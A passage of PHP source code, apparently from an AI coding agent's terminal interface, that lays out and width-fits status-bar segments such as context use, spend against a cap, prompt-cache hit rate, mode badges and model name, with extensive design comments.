        $context = Chat::mouseClicksEnabled() ? Mark::zone(self::CTXMETER_ZONE, $context) : $context;
        $bar = $context . $separator . $processing;

        // The spend readout goes in third, against whatever the two mandatory
        // pieces and the scroll reservation have left. Third because it was the
        // only one of the three that may be dropped ENTIRELY, and the cache
        // readout fitted below it now shares that property: the context
        // percentage always prints something (see contextIndicator()) and the
        // processing hint is the bar's reason for existing, while a session with
        // no cap and nothing reported has no spend to say anything about and
        // gets no segment at all. It is measured and fitted rather than appended,
        // for the reason stated below: the bar may not wrap.
        $spend = self::spendIndicator(
            $chat,
            $cols - Width::of(self::stripZoneMarkers($bar)) - $scrollReserve - Width::of($separator),
        );
        if ($spend !== '') {
            $bar = $context . $separator . $spend . $separator . $processing;
        }

        // The cache readout is fitted against whatever the spend piece left,
        // below it and above the `statusLine` command like every other
        // optional piece (prompt_plan.md P4.S3). Like spend it may vanish
        // entirely — here for lack of a reported cache split rather than for
        // lack of spend — so a session on a provider that names no buckets,
        // which is every session until a provider fills them, paints a
        // byte-identical bar to the one every width test in
        // `tests/Renderer/StatusBarSpendTest.php` measures today.
        $cache = self::cacheIndicator(
            $chat,
            $cols - Width::of(self::stripZoneMarkers($bar)) - $scrollReserve - Width::of($separator),
            $now,
        );
        if ($cache !== '') {
            $bar = $spend !== ''
                ? $context . $separator . $spend . $separator . $cache . $separator . $processing
                : $context . $separator . $cache . $separator . $processing;
        }

        // The bar is the frame's LAST line, so it is the one line that must
        // never wrap: a wrapped bar makes the frame rows+1 physical rows tall,
        // which is precisely the absolute-cursorTo row collision render()'s
        // tail clip exists to prevent (renderDiff() guards the same
        // one-logical-line-per-row invariant with Width::truncate). The scroll
        // readout is therefore fitted to whatever room the bar leaves instead
        // of being prepended unconditionally: any transcript tall enough to
        // scroll produces 2-3 digit offsets, and the long form alone pushes the
        // row past the terminal on the widths people actually use.
        //
        // No figure for "how wide the bar already is" is written here. It is a
        // FUNCTION of the terminal width and the app state, not a constant, and
        // a single number standing in for it has gone stale in this comment in
        // three consecutive rounds (see the KEY_HELP note above for the three
        // wrong values). The widths are swept and asserted instead, in
        // `tests/Renderer/StatusBarSpendTest.php`:
        // testTheIdleBarTakesExactlyTheseWidthsAtEveryTerminalWidth() pins the bar
        // itself, testTheSpendSegmentNeverWidensTheBarBeyondTheTerminalAtAnyWidth()
        // pins that the spend segment never pushes the bar past the terminal, and
        // testACappedSessionsBarFitsTheTerminalIdleAndInFlight() sweeps the capped
        // and billed states.
        //
        // "Fitted" means picking a narrower form or dropping it. The assembled
        // string is cut only by fitStatusBar()'s backstop, and only after its
        // sentinels are removed: $bar carries markPane(Pane::Menu)'s sentinel
        // PAIR, and a cut between them leaves an unclosed open marker, which
        // Scan::parse() skips - the menu zone silently stops being clickable
        // (same failure mode markPaneHeader() documents). The sentinels are
        // invisible on screen, so they come off before measuring.
        $room = $cols - Width::of(self::stripZoneMarkers($bar));
        foreach ($indicators as $indicator) {
            if (Width::of($indicator) <= $room) {
                $bar = $indicator . $bar;
                break;
            }
        }

        // `break` + one return instead of the loop's own
        // `return $indicator . $bar`, so the `statusLine` segment below is
        // reached whether or not a scroll readout was prepended. Behaviour of
        // the loop itself is unchanged: it still takes the FIRST form that fits
        // and stops.
        //
        // WHAT THIS COMMENT SAID, and why it is being replaced rather than
        // deleted: "the four `return $indicator . $bar` this loop used to
        // have", and that the segment "is reached on every path". Both are
        // false and both were checkable. `git show ae30fee5:src/Renderer.php |
        // grep -c 'return $indicator . $bar'` is 1, not 4 — there was one
        // return, inside the loop. And this method still has TWO earlier
        // returns that bypass this line entirely, KEY_HELP_TOO_SMALL and
        // KEY_HELP_OVER_PROMPT above; that bypass is correct (both replace the
        // whole bar with a cue that has to fit a terminal too small for the bar
        // itself, so appending a user's status line to them would defeat the
        // substitution) but it is not "every path". The rewrite is what earns
        // the `break` its place: the reason for it is the scroll-readout path,
        // not a universal one.
        //
        // The served-model segment (audit 15b-35 follow-up) is fitted after
        // the `statusLine` command, which makes it the LOWEST-priority piece
        // on the bar: see modelIndicator().
        $bar = self::withStatusLineCommand($bar, $cols);
        $model = self::modelIndicator($chat, $cols - Width::of(self::stripZoneMarkers($bar)) - Width::of($separator));
        if ($model !== '') {
            $bar .= $separator . $model;
        }

        return self::fitStatusBar($marker . $bar, $chat->cols());
    }

    /**
     * The status bar's permission-mode badge (roadmap 5.7-1), with its
     * trailing separator: the widest of {@see modeBadgeForms()} that leaves
     * the rest of the bar the floor {@see readOnlyMarker()} leaves it, else
     * the narrowest. '' in `default` mode and for a chat without a gate —
     * the mode a session starts in says nothing worth a column. The label
     * carries {@see PERMMODE_ZONE} while clicks are live.
     */
    private static function modeBadge(Chat $chat, int $room): string
    {
        $mode = $chat->currentPermissionMode();
        if ($mode === null || $mode === \SugarCraft\Code\Permissions\PermissionMode::Default) {
            return '';
        }

        $restFloor = Width::of(' · ')
            + Width::of(self::contextIndicator($chat, 0))
            + Width::of(self::stripZoneMarkers(self::fitProcessingHint($chat, 0)));

        $badge = self::firstFitting(self::modeBadgeForms($mode), $room - $restFloor);
        if (!Chat::mouseClicksEnabled() || !str_ends_with($badge, ' · ')) {
            return $badge;
        }

        return Mark::zone(self::PERMMODE_ZONE, substr($badge, 0, -strlen(' · '))) . ' · ';
    }

    /**
     * The primary-agent badge, beside the mode badge's slot. A
     * session switched with `/agent use` or the `chat.agent-cycle` chord
     * names the preset it is running as — the tools, model and permission
     * floor that preset narrowed in are otherwise invisible until a refusal
     * explains them. Absent a choice the row is empty: the plain session
     * default keeps the bar byte-for-byte what it was.
     *
     * The forms mirror {@see modeBadge()}'s discipline — the widest of
     * `agent: NAME · ` and the bare `NAME · ` that still leaves the rest of
     * the bar its floor, the narrowest taken when none does.
     */
    private static function agentBadge(Chat $chat, int $room): string
    {
        $name = $chat->primaryAgentName();
        if ($name === null) {
            return '';
        }

        $restFloor = Width::of(' · ')
            + Width::of(self::contextIndicator($chat, 0))
            + Width::of(self::stripZoneMarkers(self::fitProcessingHint($chat, 0)));

        return self::firstFitting([
            Lang::t('tui.status.agent', ['name' => $name]) . ' · ',
            $name . ' · ',
        ], $room - $restFloor);
    }

    /**
     * C-SES-7.c: the status-bar segment naming an incognito launch — one
     * that keeps no session row, no transcript and no automatic memory
     * writes. Mirrors {@see agentBadge()}'s discipline: empty when the flag
     * is not set (the plain launch's bar stays byte-for-byte what it was),
     * ` · ` separated, and given the same rest-of-bar floor.
     */
    private static function incognitoBadge(Chat $chat, int $room): string
    {
        if (!$chat->incognito()) {
            return '';
        }

        $restFloor = Width::of(' · ')
            + Width::of(self::contextIndicator($chat, 0))
            + Width::of(self::stripZoneMarkers(self::fitProcessingHint($chat, 0)));

        return self::firstFitting([
            Lang::t('chat.incognito.status') . ' · ',
        ], $room - $restFloor);
    }

    /**
     * The badge's forms, widest first. `plan` names its way out, because a
     * mode that refuses every edit is the one a user most needs to leave.
     *
     * @return list<string>
     */
    public static function modeBadgeForms(\SugarCraft\Code\Permissions\PermissionMode $mode): array
    {
        return $mode === \SugarCraft\Code\Permissions\PermissionMode::Plan
            ? [Lang::t('tui.status.mode_plan_leave') . ' · ', Lang::t('tui.status.mode_plan') . ' · ', Lang::t('tui.status.mode_plan_short') . ' · ']
            : [Lang::t('tui.status.mode', ['mode' => $mode->value]) . ' · ', $mode->value . ' · '];
    }

    /**
     * The read-only marker that leads the bar while another TUI owns this
     * session ({@see Chat::isReadOnlySession()}, audit SES-3 residual), with
     * its trailing separator, at the widest of {@see READ_ONLY_MARKER_FORMS}
     * that still leaves the rest of the bar its floor: the separator, the
     * context readout's bare percentage and the processing hint's narrowest
     * form. The narrowest form is taken when none does, and
     * {@see fitStatusBar()}'s cut then takes the rest of the row from the
     * end — the marker, being first, outlives everything else on it.
     */
    private static function readOnlyMarker(Chat $chat): string
    {
        $restFloor = Width::of(' · ')
            + Width::of(self::contextIndicator($chat, 0))
            + Width::of(self::stripZoneMarkers(self::fitProcessingHint($chat, 0)));

        return self::firstFitting(array_map(static fn (string $form): string => $form . ' · ', self::translated(self::READ_ONLY_MARKER_FORMS)), $chat->cols() - $restFloor);
    }

    /**
     * The model this chat's requests go to, at the widest form that fits
     * $room columns, or '' — the bar's LOWEST-priority segment (audit 15b-35
     * follow-up): fitted after every other piece, `statusLine` included, so
     * it can never be what crowds a readout off the row.
     *
     * THE SAME RULE AS {@see \SugarCraft\Code\Tui\Renderer::modelLabel()}:
     * the served model the backend learned (an SGLang launch on its default
     * id adopts the server's) before the configured id, both I/O-free. Only
     * an {@see EngineBackend} can say either; the echo and command backends
     * name no model, and get no segment.
     *
     * The served id is a string a REMOTE SERVER chose, so it goes through
     * {@see oneLine()} ({@see untrusted()} plus the fold to one row): no
     * escape, control byte or line break reaches the bar, and no zone
     * sentinel reaches the one row that carries a real zone.
     *
     * Forms, widest first: the whole id; the part after its last `/` (an
     * organisation prefix like `Qwen/` is the least informative part); that
     * part ellipsised, while at least {@see MODEL_SEGMENT_MIN_COLS} columns
     * are left — a stub shorter than that names no model; then nothing.
     * That total collapse is silent by design: it is the ladder's recorded
     * lowest-priority exit (CC-UXD-11), reached only after every higher
     * piece has kept its room.
     */
    private static function modelIndicator(Chat $chat, int $room): string
    {
        $backend = $chat->backend();
        if (!$backend instanceof \SugarCraft\Code\Backend\EngineBackend || $room < 1) {
            return '';
        }

        $id = trim(self::oneLine($backend->servedModel() ?? $backend->model()));
        if ($id === '') {
            return '';
        }

        if (Width::of($id) <= $room) {
            return $id;
        }

        $slash = strrpos($id, '/');
        $short = $slash === false ? $id : substr($id, $slash + 1);
        if ($short !== '' && Width::of($short) <= $room) {
            return $short;
        }

        if ($short === '' || $room < self::MODEL_SEGMENT_MIN_COLS) {
            return '';
        }

        return Width::truncate($short, $room - 1) . '…';
    }

    /** The frame glyph the live spinner should paint ({@see AgentLiveRegistry}). */
    private static function liveSpinner(Chat $chat): string
    {
        return AgentLiveRegistry::spinnerGlyph($chat->agentLive()->spinnerFrame());
    }

    /**
     * The in-turn clock memos for the thinking row (ISS-103). Keyed loosely:
     * a different registry identity starts a new turn, and any frame drawn
     * with no turn in flight clears them. {@see AgentLiveRegistry}'s stored
     * clock is the ONLY time source — the view still never reads a wall
     * clock of its own.
     *
     * WHY MEMOS HERE AND NOT {@see \SugarCraft\Code\Tui\StallDetector}: the
     * thinking row measures a per-turn SILENCE GAP — seconds since streaming
     * text last grew — which is only observable at paint time, against the
     * tail the previous frame saw. StallDetector is the other shape: a
     * mutable per-agent token-RATE service (thresholdSeconds beside
     * minTokensPerSecond) that BackgroundSupervisor feeds as roster events
     * arrive. Reusing it would force rate semantics onto a gap measurement,
     * and Chat — an immutable TEA model — has no field where such a service
     * could live anyway; frame-to-frame observation belongs to the renderer,
     * which already keeps its side-channel memos keyed the same loose way.
     */
    private static ?int $turnClockOwner = null;

    private static ?float $turnClockStart = null;

    private static ?float $turnClockLastToken = null;

    private static int $turnClockTailLen = -1;

    private static function noteTurnClock(Chat $chat): void
    {
        $live = $chat->agentLive();
        $owner = \spl_object_id($live);
        $now = $live->now();

        if (self::$turnClockOwner !== $owner || self::$turnClockStart === null || $now < self::$turnClockStart) {
            self::$turnClockOwner = $owner;
            self::$turnClockStart = $now;
            self::$turnClockLastToken = $now;
            self::$turnClockTailLen = mb_strlen($chat->streamingText());

            return;
        }

        $len = mb_strlen($chat->streamingText());
        if ($len !== self::$turnClockTailLen) {
            self::$turnClockTailLen = $len;
            self::$turnClockLastToken = $now;
        }
    }

    private static function clearTurnClock(): void
    {
        self::$turnClockOwner = null;
        self::$turnClockStart = null;
        self::$turnClockLastToken = null;
        self::$turnClockTailLen = -1;
    }

    /** Seconds → `m:ss`, switching to `h:mm:ss` past an hour (AgentActivityLine's shape). */
    private static function turnClockSpan(float $seconds): string
    {
        $whole = max(0, (int) \floor($seconds));

        if ($whole >= 3600) {
            return \sprintf('%d:%02d:%02d', intdiv($whole, 3600), intdiv($whole % 3600, 60), $whole % 60);
        }

        return \sprintf('%d:%02d', intdiv($whole, 60), $whole % 60);
    }

    /**
     * The in-chat "still working" row: the live glyph, and — ISS-103 — how
     * long the turn has run. After {@see THINKING_STALL_SECONDS} without a
     * single token landing, the row says so in words, because a frozen
     * spinner and a slow model look identical otherwise.
     */
    private static function thinkingLine(Chat $chat): string
    {
        self::noteTurnClock($chat);

        $live = $chat->agentLive();
        $line = self::liveSpinner($chat) . ' ' . Lang::t('tui.chat.assistant_thinking');

        $elapsed = $live->now() - (self::$turnClockStart ?? $live->now());
        if ($elapsed >= 1.0) {
            $line .= ' · ' . self::turnClockSpan($elapsed);
        }

        $silent = $live->now() - (self::$turnClockLastToken ?? $live->now());
        if ($silent >= self::THINKING_STALL_SECONDS) {
            $line .= ' · ' . Lang::t('tui.chat.thinking_stalled', ['gap' => self::turnClockSpan($silent)]);
        }

        return $line;
    }

    /** Silence this long with no token growth turns the thinking row blunt. */
    private const THINKING_STALL_SECONDS = 60.0;

    /**
     * The processing hint at the widest form that fits $room columns, or its
     * narrowest form when none does ({@see fitStatusBar()} then cuts the bar).
     *
     * Forms are listed widest first and drop the least useful piece first.
     * Idle: "Enter to send" goes first (it is what every input box does), then
     * "/exit or" (Ctrl+C alone still quits), then the quit hint, and the
     * `Ctrl+P menu` hint stays to the end because the palette it opens lists
     * every other action and it carries the `pane:menu` click zone. In flight:
     * the cancel key outlives "thinking…", since the transcript already shows
     * the turn is running and Esc Esc is the only way to stop it.
     *
     * Every idle form marks the menu label WHOLE, so dropping a form never
     * splits the zone's sentinel pair.
     *
     * An engine turn that reports its steps (roadmap 1.C-4) names the step it
     * is on, adds the step's context figure once the request is over its step
     * budget (roadmap 2.1), and offers the soft stop its first Escape is; once
     * that stop is asked for, the hint says the turn is stopping and that the
     * next Escape cancels at once. A turn that reports no steps keeps the
     * original forms.
     */
    private static function fitProcessingHint(Chat $chat, int $room): string
    {
        $step = $chat->liveStep();

        if (!$chat->inFlight) {
            self::clearTurnClock();
        }

        // ISS-103: one glyph for the whole frame — the registry's stored
        // spinner state, advanced only by Chat::update's pump. A turn that
        // never moves the row is a stall; the clock memos in
        // {@see self::noteTurnClock()} decide that, not this glyph.
        $spin = self::liveSpinner($chat);

        if ($chat->inFlight && $chat->stopRequested()) {
            $stopping = $step !== null ? Lang::t('tui.status.stopping_after_step', ['step' => $step->step]) : Lang::t('tui.status.stopping');
            $forms = [
                $spin . ' ' . $stopping . ' · ' . Lang::t('tui.status.esc_cancel_now'),
                $spin . ' ' . $stopping,
                $spin . ' ' . Lang::t('tui.status.stopping_ellipsis'),
                $spin,
            ];
        } elseif ($chat->inFlight && $step !== null) {
            $tag = Lang::t('tui.status.step', ['step' => $step->step]);
            if ($step->pressure?->isOverBudget() === true) {
                $tag .= ' · ' . Lang::t('tui.status.step_ctx', ['percent' => $step->pressure->percentOfWindow()]);
            }
            $forms = [
                $spin . ' ' . $tag . ' · ' . Lang::t('tui.status.thinking') . ' · ' . Lang::t('tui.status.esc_stop_or_cancel'),
                $spin . ' ' . $tag . ' · ' . Lang::t('tui.status.esc_stop_or_cancel'),
                $spin . ' ' . $tag . ' · ' . Lang::t('tui.status.esc_esc_cancel'),
                $spin . ' ' . $tag,
                $spin,
            ];
        } elseif ($chat->inFlight) {
            $forms = [
                $spin . ' ' . Lang::t('tui.status.thinking') . ' · ' . Lang::t('tui.status.esc_esc_cancel'),
                $spin . ' ' . Lang::t('tui.status.esc_esc_cancel'),
                $spin . ' ' . Lang::t('tui.status.thinking'),
                $spin,
            ];
        } else {
            $menu = self::markPane(Pane::Menu, Lang::t('tui.status.menu'));
            $forms = [
                Lang::t('tui.status.enter_to_send') . ' · ' . $menu . ' · ' . Lang::t('tui.status.exit_or_quit'),
                $menu . ' · ' . Lang::t('tui.status.exit_or_quit'),
                $menu . ' · ' . Lang::t('tui.status.quit'),
                $menu,
                self::markPane(Pane::Menu, Lang::t('tui.status.menu_short')),
            ];
        }

        return self::firstFitting($forms, $room);
    }

    /**
     * The first of $forms whose painted width (zone sentinels excluded) is at
     * most $room, or the last form when none is.
     *
     * @param non-empty-list<string> $forms widest first
     */
    private static function firstFitting(array $forms, int $room): string
    {
        foreach ($forms as $form) {
            if (Width::of(self::stripZoneMarkers($form)) <= $room) {
                return $form;
            }
        }

        return $forms[\count($forms) - 1];
    }

    /**
     * The status bar held to $cols columns: the backstop under the fitting
     * that {@see renderStatusBar()} does piece by piece (audit 15b-09).
     *
     * Reached only when even the narrowest forms do not fit, which is a
     * terminal of about a dozen columns or fewer. The bar is the frame's
     * last row, and an over-wide last row is soft-wrapped by the terminal,
     * which breaks the absolute-cursorTo repaint the tail clip protects.
     *
     * The cut is budgeted left to right on marker-STRIPPED widths (so the
     * painted text is exactly what cutting the stripped bar gives), and each
     * zone is then re-wrapped around the part of its content that survived,
     * so `pane:menu` stays clickable on a crowded bar. A zone cut to nothing
     * is dropped whole; a sentinel pair is never cut in half. The bar carries
     * no SGR, so {@see Width::truncate()} dropping escapes loses nothing.
     */
    private static function fitStatusBar(string $bar, int $cols): string
    {
        $visible = self::stripZoneMarkers($bar);
        if (Width::of($visible) <= $cols) {
            return $bar;
        }

        $cols = max(0, $cols);
        // Budget the bar left to right from marker-stripped widths, so the
        // visible result is exactly what a cut of the stripped bar gives, and
        // re-wrap each zone around whatever of its content survived. A zone
        // whose content is cut to nothing is dropped; a surviving one stays
        // clickable (the `pane:menu` cell on a crowded bar).
        $open = '\x{E000}';
        $close = '\x{E001}';
        $parts = preg_split(
            '/(' . $open . '([A-Za-z0-9._:-]+)' . $close . '(.*?)' . $open . '\/\2' . $close . ')/su',
            $bar,
            -1,
            PREG_SPLIT_DELIM_CAPTURE,
        );
        if ($parts === false) {
            return Width::truncate($visible, $cols);
        }

        $out = '';
        $room = $cols;
        // Pieces repeat as [plain, whole-zone, id, content] ... [plain].
        for ($i = 0, $n = \count($parts); $i < $n; $i += 4) {
            $plain = self::stripZoneMarkers($parts[$i]);
            $cut = $room > 0 ? Width::truncate($plain, $room) : '';
            $out .= $cut;
            $room -= Width::of($cut);

            if (!isset($parts[$i + 3])) {
                break;
            }
            $content = $room > 0 ? Width::truncate(self::stripZoneMarkers($parts[$i + 3]), $room) : '';
            if ($content !== '') {
                $out .= Mark::zone($parts[$i + 2], $content);
                $room -= Width::of($content);
            }
        }

        return $out;
    }

    /**
     * The `statusLine` command's output appended to the assembled bar, or the
     * bar unchanged.
     *
     * FITTED LAST, AFTER THE SCROLL READOUT HAS BEEN PLACED, which is the whole
     * of its priority claim. {@see renderStatusBar()} documents four
     * variable-length pieces fitted in priority order with the lowest last;
     * this is a FIFTH, and it is below all four. Two reasons it has to be:
     * it is the only piece whose content this process did not compute, and
     * dropping it costs a readout the user can also get by other means, while
     * dropping the context percentage or the scroll offset costs information
     * only the bar carries. Measuring against `$bar` after the prepend rather
     * than before is what makes "below the scroll readout" true rather than
     * merely intended — measured before, a wide status line would have taken
     * the room the scroll offset was about to claim.
     *
     * {@see untrusted()}, NOT a bare {@see Sanitize::untrusted()}, and the
     * difference is the security half. The runner has already stripped
     * ANSI/C0/C1 and collapsed the newlines
     * ({@see \SugarCraft\Code\Config\StatusLineCommand::oneLine()}), so the
     * sanitiser here is idempotent — what this call ADDS is the zone-sentinel
     * strip. `U+E000`/`U+E001` are well-formed Private-Use codepoints that
     * `Sanitize::untrusted()` passes through untouched, so a status command
     * emitting them would reach {@see scanRoot()}'s parser verbatim and either
     * throw the whole frame's click zones away (duplicate ids make
     * `Scan::parse()` throw) or register attacker-chosen boxes in the hit-test
     * registry {@see Chat::zoneAt()} reads. The bar is the ONE row that already
     * carries a real zone (`pane:menu`), so it is the worst row to admit a
     * forged one on.
     *
     * {@see Width::truncate()} iterates grapheme
     * CLUSTERS, so it cannot cut a base character away from its combining
     * marks. `clipToWidth()` is now cluster-safe on that same primitive
     * (tui-F-3), but it also applies an already-fits early return and its own
     * column accounting, so this segment clips through {@see Width} directly. The clip announces itself with an ellipsis, the same way
     * {@see \SugarCraft\Code\Hooks\ScriptHook::clip()} does, so a status
     * line that is being truncated reads as truncated rather than as a command
     * that stopped talking mid-word.
     *
     * A bar that is ALREADY at or past $cols gets no segment at all — `$room`
     * is then <= 0 and this returns early. That is the same guard the queued
     * -prompt segment uses: {@see fitStatusBar()} would cut a segment that did
     * not fit, and an ellipsised stub of a status line says nothing.
     *
     * WHAT THE CACHED LINE COSTS PER FRAME: nothing beyond the clip. The
     * sanitised line and its width are computed once, where the line is
     * written ({@see \SugarCraft\Code\Config\StatusLineCommand::settle()} /
     * `refresh()`), and read here as plain statics; only a line that must be
     * truncated pays a walk.
     *
     * @param int $cols the terminal width from the last
     *        {@see \SugarCraft\Core\Msg\WindowSizeMsg}, which is the size
     *        truth this frame is being laid out against
     */
    private static function withStatusLineCommand(string $bar, int $cols): string
    {
        $line = StatusLineCommand::display();
        if ($line === '') {
            return $bar;
        }

        $separator = ' · ';
        $room = $cols - Width::of(self::stripZoneMarkers($bar)) - Width::of($separator);
        if ($room < 1) {
            return $bar;
        }

        if (StatusLineCommand::displayWidth() > $room) {
            // $room >= 1, so the ellipsis always has its own column and
            // truncate() is asked for a non-negative width.
            $line = Width::truncate($line, $room - 1) . '…';
        }

        return $bar . $separator . $line;
    }

    /**
     * The status bar's spend readout: what this session has cost in dollars,
     * and the cap if one is set (Phase 5 item 7).
     *
     * Empty string — no segment at all — when the session has neither a cap nor
     * a reported spend, which is every offline run, every
     * `$CANDY_CODE_BACKEND_CMD`/`$CANDY_CODE_BACKEND_CMD_STREAM` shell-out run
     * and every streamed session whose provider
     * sends no usage block. A `$0.0000` on those would cost columns to say
     * nothing, and worse, would say the wrong thing: see
     * {@see \SugarCraft\Code\Chat::hasReportedSpend()}.
     *
     * `$?` is how an UNREPORTED spend prints when a cap IS set. That case needs
     * saying out loud rather than being hidden, because the cap is then inert —
     * {@see \SugarCraft\Code\Chat::spendCapRefusal()} fails open on an
     * unreported session — and a user who typed `/budget 5` is entitled to know
     * the guard they asked for is not measuring anything. `$0.0000 of $5.0000`
     * would have claimed the opposite.
     *
     * Both figures use the same four-decimal spelling
     * {@see \SugarCraft\Code\Util\TokenTracker::summary()} uses, so the pair
     * is comparable digit for digit and the bar agrees with `/budget`'s own
     * output rather than rounding differently from it.
     *
     * These are DOLLARS against PROVIDER-COUNTED tokens. The segment to the left
     * is a script-weighted character estimate ({@see \SugarCraft\Code\Util\TokenEstimate})
     * wearing a `~`. The two are never combined, and the
     * `$` is what keeps them distinguishable at a glance — see {@see \SugarCraft\Code\Usage}.
     *
     * $room is the columns left after the two mandatory segments and the scroll
     * reservation. Forms are tried widest-first exactly as
     * {@see contextIndicator()} does, but with NO last-resort form: this one
     * returns '' rather than push the bar into {@see fitStatusBar()}'s cut.
     */
    private static function spendIndicator(Chat $chat, int $room): string
    {
        $cap = $chat->maxCostUsd();
        // Roadmap 1.C-4: while an engine turn runs, the steps it has already
        // been billed for (its `usage` frames, delegated runs included) count
        // now rather than when the turn settles — the session tracker only
        // learns them from the settled reply, and liveUsage() is null from
        // that same update on, so nothing is counted twice.
        $live = $chat->liveUsage()?->turnUsage;
        $reported = $chat->hasReportedSpend() || $live !== null;
        $spentUsd = $chat->spentUsd() + ($live?->costUsd ?? 0.0);
        // Uncapped, a figure only earns its columns once there is money in it:
        // a backend that reports tokens but has no pricing would otherwise
        // print `$0.0000` for the life of the session. With a cap set the
        // figure stays, even at zero — it is the reading against that cap.
        if ($cap === null && (!$reported || $spentUsd <= 0.0)) {
            return '';
        }

        $spent = $reported ? '$' . number_format($spentUsd, 4, '.', '') : '$?';
        $forms = $cap === null
            ? [$spent]
            : [
                Lang::t('tui.status.spend_of_cap', ['spent' => $spent, 'cap' => '$' . number_format($cap, 4, '.', '')]),
                $spent . '/$' . number_format($cap, 4, '.', ''),
                $spent,
            ];

        foreach ($forms as $form) {
            if (Width::of($form) <= $room) {
                return $form;
            }
        }

        return '';
    }

    /**
     * The status bar's cache-health readout: the share of the last reported
     * prompt that the provider served from its prompt cache, and the age of
     * that report (prompt_plan.md P4.S3; prompt_expand.md §9.14 — the idea is
     * `leeguooooo/claude-code-usage-bar`'s prompt-cache-age status line, §7.9).
     *
     * ## THE FORMULA, derived from the merged {@see Usage} bucket semantics
     *
     * Over the NEWEST history entry whose usage carries a computable,
     * non-degenerate prompt-side split — that is, the newest one with
     * {@see Usage::promptTokens()} non-null and positive, which by P4.S1's
     * shipped semantics means all three prompt buckets
     * (`inputTokens`, `cacheReadTokens`, `cacheCreationTokens`) were
     * reported:
     *
     *     hitPercent = round(cacheReadTokens / promptTokens() * 100)
     *     ageSeconds = floor(now - entry.createdAt)          (clamped at 0)
     *
     * with `promptTokens() = cacheRead + cacheCreation + input` (§9.14's
     * "total = cache_read + cache_creation + input", `input_tokens` counting
     * only what follows the last breakpoint). `Usage` clamps negatives to zero
     * at construction, so the identity makes `hitPercent` land in [0, 100] by
     * arithmetic alone — there is nothing to clamp here, and a second clamp
     * would only hide a broken sum.
     *
     * One measured caveat to that honesty: a bucket trio whose sum passes
     * `PHP_INT_MAX` DOES break it — {@see Usage::promptTokens()} then returns
     * a float against its `?int` and the `TypeError` thrown out of
     * `renderStatusBar()` costs the whole frame (MEASURED at review-1:
     * 4.6e18 × 3 fatals, 1e18 × 3 does not) — but per-call buckets — and
     * even the turn-merged ones this path actually reads (`Usage::sum()` at
     * `EngineBackend::complete()`, `Runtime`'s stream) — sit orders below
     * that, so the honest guard belongs inside
     * {@see Usage::promptTokens()} itself; recorded here, escalated by the
     * lead, deliberately not clamped here.
     *
     * WHY THE NEWEST USABLE REPORT rather than a session aggregate: the two
     * numbers must describe the SAME call (one domain, not a session average
     * quoted beside one call's timestamp), and a session mean blends the cold
     * first write in forever while a mid-session invalidator hides underneath
     * it — the exact regression this readout exists to notice. An older entry
     * is only used because the newer ones said nothing yet.
     *
     * WHY EACH GUARD, each one pinned by a test:
     *  - `promptTokens()` null: an unreported bucket is not a zero —
     *    {@see Usage}'s "Zero is not the same as unknown" — so the entry
     *    carries no honest rate and the walk moves to the next older one.
     *    Every pre-split provider answer arrives this way.
     *  - THE ONE EXCEPTION (step 0.13-b): creation unreported while read and
     *    input are both reported is the OpenAI-shaped wire (sglang, custom),
     *    whose protocol has no cache-write field to report. Its input is
     *    already the uncached remainder, so the share is
     *    `cacheReadTokens / (cacheReadTokens + inputTokens)` — still two
     *    MEASURED buckets, nothing invented. An SGLang server started without
     *    `--enable-cache-report` reports no `cached_tokens`, so read stays
     *    null and the segment stays absent, which is correct.
     *  - `promptTokens() === 0`: a prompt of exactly zero measured tokens has
     *    no cache share; displaying 0% would assert a miss the provider never
     *    counted. Skip, as for unreported.
     *  - age clamped at 0: a clock that steps backwards (NTP) must not paint a
     *    negative age; zero is the truthful floor.
     *  - `hitPercent === 0` from REPORTED buckets renders: a measured total
     *    miss is the Phase-3/Phase-10 regression signal — suppressing it
     *    would hide exactly what the step set out to surface.
     *
     * The age is printed, never compared against a TTL: prompt_expand.md
     * §4.16's 5-minute/1-hour windows are Claude Code's product configuration
     * for Anthropic's cache, not a bound this deployment's provider promises
     * (an SGLang radix cache expires differently again), so colouring the
     * readout by an assumed window would assert an expiry nobody reported.
     *
     * Like {@see spendIndicator()} this may vanish entirely — down to no
     * segment at all — rather than overflow the one line the bar must never
     * wrap; unlike it, nothing here prints on an UNREPORTED figure. $room is
     * the columns the seniors on the row have left; forms are tried
     * widest-first.
     */
    private static function cacheIndicator(Chat $chat, int $room, ?float $now = null): string
    {
        // Reverse walk, first carrier wins — see the docblock's "newest
        // usable report" reasoning. Walked by index rather than array_reverse()
        // (v4:F18): the copy would materialise the FULL transcript on every
        // paint frame, while only the newest carrier is ever read. History is
        // a list (never key-hole-punched), so the indexed access is total.
        // A session with no carrier (an offline backend, or no answer yet) is
        // walked to its start, so the carrier is kept per history
        // ({@see HistoryMemo}); only the age is read fresh each frame.
        $history = $chat->history;
        $carrier = HistoryMemo::remember(null, 'renderer.cacheCarrier', $history, static function () use ($history): ?array {
            for ($i = count($history) - 1; $i >= 0; --$i) {
                $message = $history[$i];
                $usage = $message->usage;
                if ($usage === null) {
                    continue;
                }

                $prompt = $usage->promptTokens();
                // Step 0.13-b: an OpenAI-shaped provider (sglang, custom) has no
                // cache-WRITE field at all, so creation is unreported on every
                // answer and promptTokens() refuses forever. Read and input are
                // still both MEASURED there — its input is prompt minus the
                // cached share — so the share is read / (read + input). Only
                // when creation is unreported; a reported creation keeps the
                // three-bucket identity above, and promptTokens() itself is left
                // alone because calibration reads it.
                if ($prompt === null
                    && $usage->cacheCreationTokens === null
                    && $usage->cacheReadTokens !== null
                    && $usage->inputTokens !== null
                ) {
                    $prompt = $usage->cacheReadTokens + $usage->inputTokens;
                }
                if ($prompt === null || $prompt <= 0) {
                    continue;
                }

                // A non-null $prompt is exactly the guard that says cacheReadTokens
                // was reported (by both branches above).
                return [(int) round($usage->cacheReadTokens / $prompt * 100), $message->createdAt];
            }

            return null;
        });
        $read = $carrier[0] ?? null;
        $age = $carrier === null ? null : max(0, (int) floor(($now ?? microtime(true)) - $carrier[1]));

        if ($read === null || $age === null) {
            return '';
        }

        $ageText = self::formatCacheAge($age);
        $forms = [
            Lang::t('tui.status.cache_age', ['percent' => $read, 'age' => $ageText]),
            Lang::t('tui.status.cache', ['percent' => $read]),
        ];

        foreach ($forms as $form) {
            if (Width::of($form) <= $room) {
                return $form;
            }
        }

        return '';
    }

    /**
     * A cache age in the coarse one-word form the bar has room for: seconds
     * while the readout is fresh enough to say them, then minutes, hours,
     * days. Flooring is deliberate — an age rounded UP would announce an
     * expiry a second early, and the number reads as an age, not a countdown.
     */
    private static function formatCacheAge(int $seconds): string
    {
        if ($seconds < 60) {
            return $seconds . 's';
